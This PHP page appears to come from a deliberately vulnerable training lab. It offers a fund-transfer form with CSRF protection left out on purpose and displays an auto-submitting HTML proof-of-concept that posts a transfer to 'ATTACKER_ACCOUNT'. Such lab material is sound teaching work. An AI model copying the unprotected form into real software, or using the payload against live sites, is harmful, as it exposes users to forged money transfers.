<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'CSRF Transfer';
include '../includes/header.php';
$msg='';
if($_SERVER['REQUEST_METHOD']==='POST'){
    $to=$_POST['to']??'';
    $amount=$_POST['amount']??0;
    siem_log($conn,'CRITICAL','CSRF_TRANSFER',"Funds transfer CSRF: to=$to amount=$amount",'');
    $msg="Transferred ₹".htmlspecialchars($amount)." to ".htmlspecialchars($to)." (simulated)";
}
?>
<div class="container">
<div class="page-title">🔁 CSRF — Fund Transfer</div>
<div class="page-desc">ID: csrf-03 | CRITICAL — No CSRF protection on fund transfer</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">💸 Transfer Funds</div>
  <?php if($msg): ?><div class="alert alert-danger">⚠️ <?php echo $msg; ?></div><?php endif; ?>
  <form method="POST">
    <div class="form-group"><label>To Account</label><input type="text" name="to" placeholder="account number"></div>
    <div class="form-group"><label>Amount (₹)</label><input type="number" name="amount" placeholder="0.00"></div>
    <button type="submit" class="btn btn-danger">💸 Transfer</button>
  </form>
</div>
<div class="card">
  <div class="card-title">💡 CSRF Fund Transfer PoC</div>
  <div class="terminal">&lt;html&gt;&lt;body&gt;
&lt;form action="http://localhost/vulnapp/labs/csrf_transfer.php" method="POST"&gt;
  &lt;input type="hidden" name="to" value="ATTACKER_ACCOUNT"&gt;
  &lt;input type="hidden" name="amount" value="99999"&gt;
&lt;/form&gt;
&lt;script&gt;document.forms[0].submit();&lt;/script&gt;
&lt;/body&gt;&lt;/html&gt;</div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
